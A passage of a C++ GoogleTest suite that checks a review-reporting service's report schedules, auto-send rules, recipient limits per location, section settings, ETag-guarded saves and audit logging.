    EXPECT_EQ(report(id).at("auto_send_status").as_string(), "pending");
    EXPECT_TRUE(channel_.sent.empty());
    EXPECT_EQ(count("notification_deliveries"), 0);
    EXPECT_EQ(count("audit_log WHERE action = 'report.send'"), 0);

    // A person sends it, to the union of the location's schedules' recipients.
    const auto sent = post(std::format("/api/reports/{}/send", id));
    ASSERT_EQ(sent.status, 200u) << sent.body;
    ASSERT_EQ(channel_.sent.size(), 1u);
    EXPECT_EQ(channel_.sent[0].recipient, "manager@spa.example");
    EXPECT_EQ(json(sent).at("auto_send_status").as_string(), "pending");
}

// A person who switches a schedule, or its sending by itself, off while its report builds is obeyed: the
// switches are read again when the report becomes ready (D-111 point 4).
TEST_F(Reports, AScheduleSwitchedOffWhileItsReportBuildsSendsNothing) {
    add_review(chelsea_, "a1", 5, "2026-11-09T15:00:00Z", "Lovely");
    sending_on();
    connect_mailbox();
    const auto quiet = schedule(chelsea_, R"("auto_send": true, "recipients": ["owner@spa.example"])");
    const auto off = schedule(chelsea_, R"("auto_send": true, "time": "10:00", "recipients": ["manager@spa.example"])");
    const auto nothing_sent = [&](std::int64_t schedule_id) {
        const auto id = value<std::int64_t>(std::format("SELECT id FROM reports WHERE schedule_id = {}", schedule_id));
        EXPECT_EQ(status(id), "ready");
        EXPECT_EQ(report(id).at("auto_send_status").as_string(), "pending");
        EXPECT_TRUE(channel_.sent.empty());
        EXPECT_EQ(count("notification_deliveries"), 0);
        EXPECT_EQ(count("audit_log WHERE action = 'report.send'"), 0);
        return id;
    };

    // Its sending by itself switched off, its recipients kept.
    clock_.advance(2h);
    ASSERT_EQ(await(reporter_->start_due()), 1);
    ASSERT_EQ(change_schedule(chelsea_, quiet, R"("auto_send": false)").status, 200u);
    run_jobs();
    const auto first = nothing_sent(quiet);

    // The schedule itself switched off, its sending by itself kept.
    clock_.advance(1h);
    ASSERT_EQ(await(reporter_->start_due()), 1);
    ASSERT_EQ(change_schedule(chelsea_, off, R"("enabled": false)").status, 200u);
    EXPECT_TRUE(listed_schedule(chelsea_, off).at("auto_send").as_bool());
    run_jobs();
    nothing_sent(off);

    // A person can still send it, to the union.
    const auto sent = post(std::format("/api/reports/{}/send", first));
    ASSERT_EQ(sent.status, 200u) << sent.body;
    ASSERT_EQ(channel_.sent.size(), 2u);
    EXPECT_EQ(channel_.sent[0].recipient, "manager@spa.example");
    EXPECT_EQ(channel_.sent[1].recipient, "owner@spa.example");
}

// A schedule sends only to addresses of its report's own location: if a schedule and its report ever named
// different locations, the schedule's send would find nobody (written in this test's throwaway database).
TEST_F(Reports, AScheduleThatNamesAnotherLocationThanItsReportSendsNothing) {
    add_review(chelsea_, "a1", 5, "2026-11-09T15:00:00Z", "Lovely");
    sending_on();
    connect_mailbox();
    const auto moved = schedule(chelsea_, R"("auto_send": true, "recipients": ["uptown@spa.example"])");
    clock_.advance(2h);
    ASSERT_EQ(await(reporter_->start_due()), 1);
    exec(std::format("UPDATE report_schedules SET location_id = {} WHERE id = {}", uptown_, moved));
    run_jobs();

    const auto id = value<std::int64_t>("SELECT id FROM reports");
    EXPECT_EQ(value<std::int64_t>(std::format("SELECT schedule_id FROM reports WHERE id = {}", id)), moved);
    EXPECT_EQ(status(id), "ready");
    EXPECT_EQ(report(id).at("auto_send_status").as_string(), "pending");
    EXPECT_TRUE(channel_.sent.empty());
    EXPECT_EQ(count("notification_deliveries"), 0);
}

TEST_F(Reports, APersonsSendMayGoToAnyRecipientOfTheLocationsSchedulesAndNoOther) {
    add_review(chelsea_, "a1", 5, "2026-10-05T15:00:00Z", "Lovely");
    const auto id = generate(chelsea_);
    const auto path = std::format("/api/reports/{}/send", id);
    schedule(chelsea_, R"("recipients": ["owner@spa.example"])");
    recipients(chelsea_, R"(["manager@spa.example"])");
    recipients(uptown_, R"(["uptown@spa.example"])");
    sending_on();
    connect_mailbox();

    // An address of another location's schedule is refused, and nothing is sent, not even to the others.
    const auto outsider = post(path, R"({"recipients": ["owner@spa.example", "uptown@spa.example"]})");
    EXPECT_EQ(outsider.status, 400u) << outsider.body;
    EXPECT_EQ(error_message(outsider), "\"uptown@spa.example\" is not a recipient of this location's report schedules.");
    EXPECT_TRUE(channel_.sent.empty());
    EXPECT_EQ(count("notification_deliveries"), 0);

    // The disabled schedule's address alone.
    ASSERT_EQ(post(path, R"({"recipients": ["manager@spa.example"]})").status, 200u);
    ASSERT_EQ(channel_.sent.size(), 1u);
    EXPECT_EQ(channel_.sent[0].recipient, "manager@spa.example");

    // Without a list: both schedules' addresses.
    ASSERT_EQ(post(path).status, 200u);
    ASSERT_EQ(channel_.sent.size(), 3u);
    EXPECT_EQ(channel_.sent[1].recipient, "manager@spa.example");
    EXPECT_EQ(channel_.sent[2].recipient, "owner@spa.example");
    EXPECT_EQ(count("notification_deliveries WHERE recipient = 'uptown@spa.example'"), 0);
}

TEST_F(Reports, ADisabledScheduleAndASwitchedOffLocationRunNothing) {
    const auto off = schedule(chelsea_, R"("frequency": "daily", "time": "09:00", "enabled": false)");
    schedule(buffet_, R"("frequency": "daily", "time": "09:00")");
    switch_location(buffet_, false);
    clock_.advance(2h);
    EXPECT_EQ(await(reporter_->start_due()), 0);
    // Switched on at 09:00 sharp or later: its next run is tomorrow's.
    ASSERT_EQ(change_schedule(chelsea_, off, R"("enabled": true)").status, 200u);
    EXPECT_EQ(await(reporter_->start_due()), 0);
    clock_.advance(24h);
    EXPECT_EQ(await(reporter_->start_due()), 1);
}

TEST_F(Reports, SchedulesAreMadeChangedAndDeletedByPeople) {
    const auto bad = [&](const std::string& rest) { return add_schedule(chelsea_, rest).status; };
    EXPECT_EQ(bad(R"("frequency": "hourly")"), 400u);
    EXPECT_EQ(bad(R"("frequency": "weekly")"), 400u);  // no weekday
    EXPECT_EQ(bad(R"("frequency": "monthly", "month_day": 31)"), 400u);
    // A day that fits no int is refused, not narrowed into one that passes.
    EXPECT_EQ(bad(R"("frequency": "weekly", "weekday": 4294967297)"), 400u);
    EXPECT_EQ(bad(R"("frequency": "monthly", "month_day": 4294967297)"), 400u);
    EXPECT_EQ(bad(R"("frequency": "weekly", "weekday": -4294967295)"), 400u);
    EXPECT_EQ(bad(R"("frequency": "monthly", "month_day": -4294967295)"), 400u);
    EXPECT_EQ(bad(R"("time": "25:00")"), 400u);
    EXPECT_EQ(bad(R"("time_zone": "America/New_York")"), 400u);  // a schedule has no zone of its own (D-109)
    const auto elsewhere = std::format(R"({{"format": "html", "sections": ["summary"], "schedules": [{}]}})", boost::json::serialize(schedule_object("")));
    EXPECT_EQ(put(report_settings_path(999999), elsewhere, if_match(R"(")" + std::string(64, '0') + R"(")")).status, 404u);
    EXPECT_EQ(schedule_count(chelsea_), 0u);

    const auto id = schedule(chelsea_, R"("frequency": "weekly", "weekday": 1, "time": "08:30")");
    auto made = listed_schedule(chelsea_, id);
    EXPECT_EQ(made.at("time").as_string(), "08:30");
    EXPECT_EQ(made.at("weekday").as_int64(), 1);
    EXPECT_FALSE(made.at("auto_send").as_bool());  // off unless a person says otherwise
    EXPECT_TRUE(made.at("enabled").as_bool());
    // A second schedule for the same location is fine.
    schedule(chelsea_, R"("frequency": "monthly", "month_day": 5)");
    EXPECT_EQ(schedule_count(chelsea_), 2u);

    // Weekly to monthly: the weekday goes, whatever was sent, and the day of the month is needed.
    EXPECT_EQ(change_schedule(chelsea_, id, R"("frequency": "monthly")").status, 400u);
    const auto changed = change_schedule(chelsea_, id, R"("frequency": "monthly", "month_day": 10, "auto_send": true)");
    ASSERT_EQ(changed.status, 200u) << changed.body;
    EXPECT_TRUE(schedule_in(json(changed), id).at("weekday").is_null());
    EXPECT_EQ(schedule_in(json(changed), id).at("month_day").as_int64(), 10);
    EXPECT_EQ(count("audit_log WHERE action = 'report_schedule.update'"), 1);
    // The same values again: nothing changed, nothing recorded.
    EXPECT_EQ(change_schedule(chelsea_, id, R"("auto_send": true)").status, 200u);
    EXPECT_EQ(count("audit_log WHERE action = 'report_schedule.update'"), 1);

    // Left out of the list, it is removed; the other stays as it was.
    const auto other = read(report_settings_path(chelsea_)).at("schedules").at(1);
    EXPECT_EQ(remove_schedule(chelsea_, id).status, 200u);
    EXPECT_TRUE(listed_schedule(chelsea_, id).is_null());
    EXPECT_EQ(boost::json::serialize(listed_schedule(chelsea_, other.at("id").as_int64())), boost::json::serialize(other));
    EXPECT_EQ(count("audit_log WHERE action = 'report_schedule.delete'"), 1);
    EXPECT_EQ(count("audit_log WHERE action = 'report_schedule.create'"), 2);
}

// 4294967297 is 1 once cut to 32 bits: it must not pass the check as Monday and then break the smallint column.
TEST_F(Reports, AScheduleDayOutOfRangeIsRefusedAndChangesNothing) {
    const auto refused_unchanged = [&](std::int64_t id, const std::string& rest, const std::string& member) {
        const auto path = report_settings_path(chelsea_);
        const auto before = listed_schedule(chelsea_, id);
        const auto tag = etag(path, browser_);
        const auto response = change_schedule(chelsea_, id, rest);
        EXPECT_EQ(response.status, 400u) << response.body;
        EXPECT_EQ(json(response).at("error").at("code").as_string(), "invalid_request");
        EXPECT_THAT(response.body, HasSubstr(member));
        EXPECT_EQ(boost::json::serialize(listed_schedule(chelsea_, id)), boost::json::serialize(before));
        EXPECT_EQ(etag(path, browser_), tag);
    };
    const auto weekly = schedule(chelsea_, R"("frequency": "weekly", "weekday": 3)");
    refused_unchanged(weekly, R"("weekday": 4294967297)", "weekday");
    EXPECT_EQ(listed_schedule(chelsea_, weekly).at("weekday").as_int64(), 3);
    const auto monthly = schedule(chelsea_, R"("frequency": "monthly", "month_day": 12)");
    refused_unchanged(monthly, R"("month_day": 4294967297)", "month_day");
    EXPECT_EQ(listed_schedule(chelsea_, monthly).at("month_day").as_int64(), 12);
    EXPECT_EQ(count("audit_log WHERE action = 'report_schedule.update'"), 0);

    // A day the frequency does not use is dropped before it is checked, whatever it is.
    const auto daily = schedule(chelsea_, R"("frequency": "daily", "weekday": 4294967297)");
    EXPECT_TRUE(listed_schedule(chelsea_, daily).at("weekday").is_null());
}

TEST_F(Reports, ADeletedScheduleLeavesItsReports) {
    const auto id = schedule(chelsea_, R"("frequency": "daily", "time": "09:00")");
    clock_.advance(2h);
    ASSERT_EQ(await(reporter_->start_due()), 1);
    run_jobs();
    EXPECT_EQ(remove_schedule(chelsea_, id).status, 200u);
    const auto listed = read("/api/reports");
    ASSERT_EQ(listed.at("total").as_int64(), 1);
    EXPECT_TRUE(listed.at("items").at(0).at("schedule_id").is_null());
    EXPECT_EQ(read("/api/reports?status=ready").at("total").as_int64(), 1);
    EXPECT_EQ(read("/api/reports?status=failed").at("total").as_int64(), 0);
}

// ---- the location's report settings (D-111) ------------------------------------------------

namespace {

// The same fixture, for the settings themselves.
class ReportSettings : public Reports {};

std::string settings_path(std::int64_t location) { return std::format("/api/locations/{}/report-settings", location); }

const std::string kAllSections =
    R"(["summary", "at_a_glance", "reviews", "topics", "employee_recognition", "highlights", "visibility"])";

// The seven sections but these.
std::string sections_without(std::initializer_list<std::string_view> left_out) {
    boost::json::array out;
    for (const auto section : domain::kReportSections) {
        if (std::ranges::find(left_out, section) == left_out.end()) out.emplace_back(section);
    }
    return boost::json::serialize(out);
}

}  // namespace

TEST_F(ReportSettings, ANewLocationHasTheDefaults) {
    gbp_.add_location("9004", "LU DREAM SPA - SoHo");
    discover();
    const auto soho = location_id("9004");
    const auto response = get(settings_path(soho), browser_);
    ASSERT_EQ(response.status, 200u) << response.body;
    EXPECT_EQ(boost::json::serialize(json(response)), boost::json::serialize(boost::json::parse(
                                                          std::format(R"({{"format": "html", "sections": {}, "schedules": []}})", kAllSections))));
    EXPECT_THAT(header(response, "ETag"), testing::MatchesRegex(R"("[0-9a-f]{64}")"));
    EXPECT_EQ(get(settings_path(999999), browser_).status, 404u);
}

TEST_F(ReportSettings, APutReplacesThemWholeWithIfMatch) {
    const auto path = settings_path(chelsea_);
    const auto read_tag = etag(path, browser_);
    const std::string body = R"({"format": "html", "sections": ["summary", "reviews"], "schedules": []})";
    const auto entries = [&] { return count("audit_log WHERE action = 'report_settings.update'"); };

    EXPECT_EQ(put(path, body).status, 428u);
    EXPECT_EQ(put(path, body, if_match(R"(")" + std::string(64, '0') + R"(")")).status, 412u);
    EXPECT_EQ(entries(), 0) << "neither changed anything";

    const auto saved = put(path, body, if_match(read_tag));
    ASSERT_EQ(saved.status, 200u) << saved.body;
    EXPECT_EQ(boost::json::serialize(json(saved).at("sections")), R"(["summary","reviews"])");
    const auto saved_tag = header(saved, "ETag");
    EXPECT_NE(saved_tag, read_tag);
    EXPECT_EQ(saved_tag, etag(path, browser_));
    EXPECT_EQ(count(std::format("audit_log WHERE action = 'report_settings.update' AND object_type = 'location' AND object_id = '{}' "
                                "AND location_id = {}",
                                chelsea_, chelsea_)),
              1);
    // The tag read before the save is stale now, even for the same body.
    EXPECT_EQ(put(path, body, if_match(read_tag)).status, 412u);

    // An equal save with the current tag changes nothing: the same tag, and no entry.
    const auto again = put(path, body, if_match(saved_tag));
    ASSERT_EQ(again.status, 200u) << again.body;
    EXPECT_EQ(header(again, "ETag"), saved_tag);
    EXPECT_EQ(entries(), 1);
    // Another location's settings are its own.
    EXPECT_EQ(boost::json::serialize(read(settings_path(uptown_)).at("sections")), boost::json::serialize(boost::json::parse(kAllSections)));
}

// Each 400 carries a current If-Match: the header and the tag are checked before the change's own limits (D-108 point 3).
TEST_F(ReportSettings, PdfIsRefusedUntilItExists) {
    const auto path = settings_path(chelsea_);
    const auto pdf = put_current(path, std::format(R"({{"format": "pdf", "sections": {}, "schedules": []}})", kAllSections));
    ASSERT_EQ(pdf.status, 400u) << pdf.body;
    EXPECT_THAT(error_message(pdf), HasSubstr("PDF reports are not supported yet"));
    const auto other = put_current(path, std::format(R"({{"format": "docx", "sections": {}, "schedules": []}})", kAllSections));
    ASSERT_EQ(other.status, 400u) << other.body;
    EXPECT_THAT(error_message(other), HasSubstr("must be html or pdf"));
    EXPECT_EQ(read(path).at("format").as_string(), "html");
    EXPECT_EQ(count("audit_log WHERE action = 'report_settings.update'"), 0);
}

TEST_F(ReportSettings, SectionsAreRefusedWhenEmptyUnknownOrRepeated) {
    const auto path = settings_path(chelsea_);
    for (const auto* sections : {"[]", R"(["summary", "pictures"])", R"(["reviews", "summary", "reviews"])"}) {
        const auto refused = put_current(path, std::format(R"({{"format": "html", "sections": {}, "schedules": []}})", sections));
        ASSERT_EQ(refused.status, 400u) << sections << ": " << refused.body;
        EXPECT_THAT(error_message(refused), HasSubstr("\"sections\"")) << sections;
    }
    EXPECT_EQ(boost::json::serialize(read(path).at("sections")), boost::json::serialize(boost::json::parse(kAllSections)));
    EXPECT_EQ(count("audit_log WHERE action = 'report_settings.update'"), 0);
}

TEST_F(ReportSettings, SectionsKeepTheirOrder) {
    const std::string reversed = R"(["visibility","highlights","employee_recognition","topics","reviews","at_a_glance","summary"])";
    ASSERT_EQ(save_report_settings(chelsea_, std::format(R"({{"sections": {}}})", reversed)).status, 200u);
    EXPECT_EQ(boost::json::serialize(read(settings_path(chelsea_)).at("sections")), reversed);
    EXPECT_EQ(value<std::string>(std::format("SELECT array_to_string(sections, ',') FROM report_settings WHERE location_id = {}", chelsea_)),
              "visibility,highlights,employee_recognition,topics,reviews,at_a_glance,summary");
}

TEST_F(Reports, AReportRecordsTheFormatAndSectionsItWasCreatedWith) {
    add_review(chelsea_, "a1", 5, "2026-10-05T15:00:00Z", "Lovely");
    ASSERT_EQ(save_report_settings(chelsea_, R"({"sections": ["reviews", "summary", "at_a_glance"]})").status, 200u);
    const auto id = generate(chelsea_);
    ASSERT_EQ(status(id), "ready");
    const auto recorded = [&] {
        const auto r = report(id);
        return std::format("{} {}", std::string(r.at("format").as_string()), boost::json::serialize(r.at("sections")));
    };
    EXPECT_EQ(recorded(), R"(html ["reviews","summary","at_a_glance"])");
    EXPECT_EQ(boost::json::serialize(data(id).at("sections")), R"(["reviews","summary","at_a_glance"])");
    EXPECT_EQ(boost::json::serialize(read(std::format("/api/reports?location_id={}", chelsea_)).at("items").at(0).at("sections")),
              R"(["reviews","summary","at_a_glance"])");
    EXPECT_THAT(value<std::string>(std::format("SELECT after::text FROM audit_log WHERE action = 'report.create' AND object_id = '{}'", id)),
                HasSubstr(R"("sections": ["reviews", "summary", "at_a_glance"])"));

    // A later save changes nothing about a report that exists (D-085).
    ASSERT_EQ(save_report_settings(chelsea_, R"({"sections": ["visibility"]})").status, 200u);
    EXPECT_EQ(recorded(), R"(html ["reviews","summary","at_a_glance"])");
    EXPECT_EQ(boost::json::serialize(data(id).at("sections")), R"(["reviews","summary","at_a_glance"])");
    // The next report is built with the new settings.
    const auto next = generate(chelsea_, "2026-09-01", "2026-09-30");
    EXPECT_EQ(boost::json::serialize(report(next).at("sections")), R"(["visibility"])");
}

TEST_F(Reports, AReportWithoutVisibilityAsksGoogleNothing) {
    using namespace std::chrono;
    add_review(chelsea_, "a1", 5, "2026-10-05T15:00:00Z", "Lovely");
    performance_.set("9001", "CALL_CLICKS", 2026y / October / 12, 9);
    performance_.keywords["9001"]["2026-10"] = {{"head spa nyc", 400, {}}};
    ASSERT_EQ(save_report_settings(chelsea_, std::format(R"({{"sections": {}}})", sections_without({"visibility"}))).status, 200u);
    const auto id = generate(chelsea_);
    ASSERT_EQ(status(id), "ready");
    EXPECT_EQ(performance_.daily_calls, 0);
    EXPECT_EQ(performance_.keyword_calls, 0);
    EXPECT_FALSE(data(id).at("visibility").at("available").as_bool());
    EXPECT_THAT(html(id), Not(HasSubstr("Visibility on Google")));
    EXPECT_THAT(html(id), Not(HasSubstr("head spa nyc")));
    EXPECT_THAT(html(id), HasSubstr("<h2>At a glance</h2>"));
}

TEST_F(Reports, AReportWithoutTheSummaryAsksNoModel) {
    const auto review = add_review(chelsea_, "a1", 5, "2026-10-05T15:00:00Z", "Lovely");
    analyze(review, "positive", R"([{"id": "treatment_quality", "polarity": "positive"}])");
    ASSERT_EQ(save_report_settings(chelsea_, std::format(R"({{"sections": {}}})", sections_without({"summary"}))).status, 200u);
    const auto id = generate(chelsea_);
    ASSERT_EQ(status(id), "ready");
    EXPECT_EQ(llm_.calls("summary"), 0u);
    EXPECT_TRUE(report(id).at("summary").is_null());
    EXPECT_TRUE(report(id).at("summary_note").is_null()) << "a section left out is not explained on the report";
    EXPECT_THAT(html(id), Not(HasSubstr("class=\"summary\"")));
}

// The summary starts from the review figures or from visibility: with neither, there is nothing to summarize,
// however the models are set up.
TEST_F(Reports, AReportWithOnlyTopicsAndTheSummaryIsNotSummarized) {
    exec("UPDATE ai_settings SET enabled = true");
    ASSERT_EQ(read("/api/ai/settings").at("models").at("summary").at("provider").as_string(), "dashscope");
    ASSERT_TRUE(llm_.configured("dashscope")) << "the summary's provider is configured";
    const auto review = add_review(chelsea_, "a1", 5, "2026-10-05T15:00:00Z", "Lovely head spa");
    analyze(review, "positive", R"([{"id": "treatment_quality", "polarity": "positive"}])");
    ASSERT_EQ(save_report_settings(chelsea_, R"({"sections": ["summary", "topics"]})").status, 200u);
    const auto id = generate(chelsea_);
    ASSERT_EQ(status(id), "ready");
    EXPECT_EQ(data(id).at("reviews").at("new_reviews").as_int64(), 1) << "the period has a new review";
    EXPECT_EQ(report(id).at("summary_note").as_string(), "There was nothing to summarize.");
    EXPECT_TRUE(report(id).at("summary").is_null());
    EXPECT_EQ(llm_.calls("summary"), 0u);
    EXPECT_THAT(html(id), HasSubstr("What reviewers talk about"));
}

TEST_F(Reports, AReportWithoutTheReviewsSectionShowsNoSeriousIssues) {
    const auto complaint = add_review(chelsea_, "b1", 1, "2026-10-07T15:00:00Z", "The room was cold");
    exec(std::format("INSERT INTO escalations (review_id, opened_at, updated_at) "
                     "VALUES ({}, '2026-10-07T16:00:00Z', '2026-10-07T16:00:00Z')",
                     complaint));
    const auto whole = generate(chelsea_);
    EXPECT_THAT(html(whole), HasSubstr("Serious issues raised by reviewers: 1 opened"));
    EXPECT_EQ(data(whole).at("escalations_opened").as_int64(), 1);

    ASSERT_EQ(save_report_settings(chelsea_, std::format(R"({{"sections": {}}})", sections_without({"reviews"}))).status, 200u);
    const auto id = generate(chelsea_);
    EXPECT_THAT(html(id), Not(HasSubstr("Serious issues")));
    EXPECT_EQ(data(id).at("escalations_opened").as_int64(), 0);
    EXPECT_EQ(data(id).at("escalations_closed").as_int64(), 0);
    // The review numbers are always computed: the headline figures are read from them.
    EXPECT_EQ(report(id).at("new_reviews").as_int64(), 1);
}

// ---- a location's report schedules, inside its report settings (D-111) ----------

namespace {

// The same fixture, for the schedules in their location's report settings.
class ReportSchedules : public Reports {
protected:
    // One member of a schedule as the location's report settings show it, as JSON text.
    std::string listed_members(std::int64_t location, std::int64_t id, std::string_view member) {
        return boost::json::serialize(listed_schedule(location, id).at(member));
    }
    // Each of the location's schedules' updated_at and last_run_on, by id, as stored.
    std::string times(std::int64_t location) {
        return value<std::string>(std::format("SELECT coalesce(string_agg(id || ' ' || updated_at::text || ' ' || coalesce(last_run_on::text, '-'), "
                                              "', ' ORDER BY id), '') FROM report_schedules WHERE location_id = {}",
                                              location));
    }
    // The location's report settings as their PUT sends them now, and the ETag they were read with.
    std::pair<boost::json::object, std::string> input(std::int64_t location) {
        const auto response = get(report_settings_path(location), browser_);
        EXPECT_EQ(response.status, 200u) << response.body;
        return {report_settings_input(json(response).as_object()), header(response, "ETag")};
    }
    http::Response save(std::int64_t location, const boost::json::object& body, const std::string& tag) {
        return put(report_settings_path(location), boost::json::serialize(body), if_match(tag));
    }
};

const std::string kReversedSections =
    R"(["visibility","highlights","employee_recognition","topics","reviews","at_a_glance","summary"])";

}  // namespace

TEST_F(ReportSchedules, ALocationHasManySchedulesEachWithItsOwnRecipientsAndSections) {
    const auto weekly = schedule(chelsea_, R"("frequency": "weekly", "weekday": 1, "recipients": ["manager@spa.example"])");
    const auto monthly = schedule(chelsea_, R"("frequency": "monthly", "month_day": 5, "recipients": ["owner@spa.example", "accounts@spa.example"],
                                             "sections": ["summary", "reviews", "visibility"])");
    const auto settings = read(report_settings_path(chelsea_));
    const auto& items = settings.at("schedules").as_array();
    ASSERT_EQ(items.size(), 2u);
    EXPECT_EQ(items.at(0).at("id").as_int64(), weekly);
    EXPECT_EQ(boost::json::serialize(items.at(0).at("recipients")), R"(["manager@spa.example"])");
    EXPECT_TRUE(items.at(0).at("sections").is_null());
    EXPECT_EQ(items.at(1).at("id").as_int64(), monthly);
    EXPECT_EQ(boost::json::serialize(items.at(1).at("recipients")), R"(["owner@spa.example","accounts@spa.example"])");
    EXPECT_EQ(boost::json::serialize(items.at(1).at("sections")), R"(["summary","reviews","visibility"])");
    for (const auto& item : items) {
        EXPECT_EQ(item.at("location_id").as_int64(), chelsea_);
        EXPECT_FALSE(item.as_object().contains("time_zone")) << "a schedule has no zone of its own";
    }
    // Under that location only.
    EXPECT_EQ(schedule_count(uptown_), 0u);
}

TEST_F(ReportSchedules, RecipientsAndSectionsKeepTheirOrderAndRecipientsAreCleaned) {
    const auto id = schedule(chelsea_, std::format(R"("recipients": [" Owner@Spa.Example ", "manager@spa.example", "OWNER@spa.example"],
                                                    "sections": {})",
                                                   kReversedSections));
    EXPECT_EQ(listed_members(chelsea_, id, "recipients"), R"(["owner@spa.example","manager@spa.example"])");
    EXPECT_EQ(listed_members(chelsea_, id, "sections"), kReversedSections);
    EXPECT_EQ(value<std::string>(std::format("SELECT array_to_string(recipients, ',') || ' ' || array_to_string(sections, ',') "
                                             "FROM report_schedules WHERE id = {}",
                                             id)),
              "owner@spa.example,manager@spa.example visibility,highlights,employee_recognition,topics,reviews,at_a_glance,summary");
    // Reversed again by a person, and read back as saved.
    ASSERT_EQ(change_schedule(chelsea_, id, R"("recipients": ["manager@spa.example", "owner@spa.example"], "sections": ["reviews", "summary"])").status,
              200u);
    EXPECT_EQ(listed_members(chelsea_, id, "recipients"), R"(["manager@spa.example","owner@spa.example"])");
    EXPECT_EQ(listed_members(chelsea_, id, "sections"), R"(["reviews","summary"])");

    // What is refused, each a 400 that says why.
    boost::json::array many;
    for (int i = 0; i < 21; ++i) many.emplace_back(std::format("person{}@spa.example", i));
    const auto refused = [&](const std::string& rest, std::string_view why) {
        const auto response = add_schedule(chelsea_, rest);
        EXPECT_EQ(response.status, 400u) << rest << ": " << response.body;
        if (response.status == 400) EXPECT_THAT(error_message(response), HasSubstr(std::string(why))) << rest;
    };
    refused(R"("recipients": ["not an address"])", "\"recipients\" must be at most 20 valid email addresses.");
    refused(std::format(R"("recipients": {})", boost::json::serialize(many)), "\"recipients\" must be at most 20");
    refused(R"("sections": [])", "\"sections\"");
    refused(R"("sections": ["summary", "pictures"])", "\"sections\"");
    refused(R"("sections": ["summary", "summary"])", "\"sections\"");
    EXPECT_EQ(schedule_count(chelsea_), 1u);
}

TEST_F(ReportSchedules, AScheduleThatIsOnNeedsARecipient) {
    const auto on = add_schedule(chelsea_, R"("recipients": [])");
    ASSERT_EQ(on.status, 400u) << on.body;
    EXPECT_EQ(error_message(on), "A schedule that is on needs at least one recipient.");
    // Off, it may wait for its recipients; switched on without one, it is refused.
    const auto id = schedule(chelsea_, R"("enabled": false, "recipients": [])");
    EXPECT_EQ(change_schedule(chelsea_, id, R"("enabled": true)").status, 400u);
    EXPECT_FALSE(listed_schedule(chelsea_, id).at("enabled").as_bool());
    // The database holds the same rule, whatever the code does.
    EXPECT_THROW(exec(std::format("UPDATE report_schedules SET enabled = true WHERE id = {}", id)), pqxx::check_violation);
}

TEST_F(ReportSchedules, APutReplacesItWholeWithIfMatch) {
    const auto id = schedule(chelsea_, "");
    auto [body, read_tag] = input(chelsea_);
    body["schedules"].as_array().at(0) = schedule_object(std::format(R"("id": {}, "time": "10:00", "recipients": ["manager@spa.example"])", id));
    const auto path = report_settings_path(chelsea_);
    const auto entries = [&] { return count("audit_log WHERE action = 'report_schedule.update'"); };

    EXPECT_EQ(put(path, boost::json::serialize(body)).status, 428u);
    EXPECT_EQ(save(chelsea_, body, R"(")" + std::string(64, '0') + R"(")").status, 412u);
    EXPECT_EQ(entries(), 0) << "neither changed anything";

    const auto saved = save(chelsea_, body, read_tag);
    ASSERT_EQ(saved.status, 200u) << saved.body;
    EXPECT_EQ(schedule_in(json(saved), id).at("time").as_string(), "10:00");
    EXPECT_EQ(boost::json::serialize(schedule_in(json(saved), id).at("recipients")), R"(["manager@spa.example"])");
    const auto saved_tag = header(saved, "ETag");
    EXPECT_NE(saved_tag, read_tag);
    EXPECT_EQ(saved_tag, etag(path, browser_));
    EXPECT_EQ(entries(), 1);
    EXPECT_EQ(count("audit_log WHERE action = 'report_settings.update'"), 0) << "the format and sections did not change";
    // The tag read before the save is stale now, even for the same body.
    EXPECT_EQ(save(chelsea_, body, read_tag).status, 412u);

    // An equal save with the current tag changes nothing: the same tag, no entry, and no new updated_at.
    const auto stored = times(chelsea_);
    const auto again = save(chelsea_, body, saved_tag);
    ASSERT_EQ(again.status, 200u) << again.body;
    EXPECT_EQ(header(again, "ETag"), saved_tag);
    EXPECT_EQ(count("audit_log WHERE action IN ('report_schedule.create', 'report_schedule.update', 'report_schedule.delete', "
                    "'report_settings.update')"),
              2)
        << "the create and the one update";
    EXPECT_EQ(times(chelsea_), stored);

    // A member left out is a 400 that names it, and changes nothing; the id among them, which a new schedule sends as null.
    for (const auto* member : {"sections", "id"}) {
        auto part = body;
        part["schedules"].as_array().at(0).as_object().erase(member);
        const auto refused = save(chelsea_, part, saved_tag);
        ASSERT_EQ(refused.status, 400u) << refused.body;
        EXPECT_THAT(error_message(refused), HasSubstr(std::format("schedules[0].{}", member)));
    }
    EXPECT_EQ(etag(path, browser_), saved_tag);
}

TEST_F(ReportSchedules, OneSaveChangesOneScheduleRemovesAnotherAndAddsAThird) {
    const auto changed = schedule(chelsea_, R"("recipients": ["manager@spa.example"])");
    const auto removed = schedule(chelsea_, R"("time": "10:00")");
    const auto kept = schedule(chelsea_, R"("time": "11:00")");
    clock_.advance(2h);  // 09:00 in New York: the first runs
    ASSERT_EQ(await(reporter_->start_due()), 1);
    const auto built = value<std::int64_t>("SELECT id FROM reports");
    exec(std::format("UPDATE reports SET schedule_id = {} WHERE id = {}", removed, built));  // as if the second had built it
    const auto ran = listed_schedule(chelsea_, changed);
    const auto untouched = listed_schedule(chelsea_, kept);
    clock_.advance(1min);

    auto [body, tag] = input(chelsea_);
    auto& schedules = body["schedules"].as_array();
    ASSERT_EQ(schedules.size(), 3u);
    schedules.at(0).as_object()["recipients"] = boost::json::array{"deputy@spa.example"};
    schedules.erase(schedules.begin() + 1);
    schedules.push_back(schedule_object(R"("frequency": "weekly", "weekday": 2)"));
    const auto saved = save(chelsea_, body, tag);
    ASSERT_EQ(saved.status, 200u) << saved.body;

    const auto answer = json(saved);
    const auto& now = answer.at("schedules").as_array();
    ASSERT_EQ(now.size(), 3u);
    // The first, in place: its id, its last run, and a new updated_at.
    EXPECT_EQ(now.at(0).at("id").as_int64(), changed);
    EXPECT_EQ(boost::json::serialize(now.at(0).at("recipients")), R"(["deputy@spa.example"])");
    EXPECT_EQ(now.at(0).at("last_run_on"), ran.at("last_run_on"));
    EXPECT_EQ(now.at(0).at("last_run_on").as_string(), "2026-11-10");
    EXPECT_EQ(now.at(0).at("created_at"), ran.at("created_at"));
    EXPECT_NE(now.at(0).at("updated_at"), ran.at("updated_at"));
    // The one left alone, as it was; the new one last, with an id of its own.
    EXPECT_EQ(now.at(1), untouched);
    EXPECT_EQ(now.at(2).at("frequency").as_string(), "weekly");
    EXPECT_GT(now.at(2).at("id").as_int64(), kept);
    // The one left out is gone, and its report stays without it.
    EXPECT_TRUE(schedule_in(json(saved), removed).is_null());
    EXPECT_EQ(count(std::format("report_schedules WHERE id = {}", removed)), 0);
    EXPECT_TRUE(report(built).at("schedule_id").is_null());
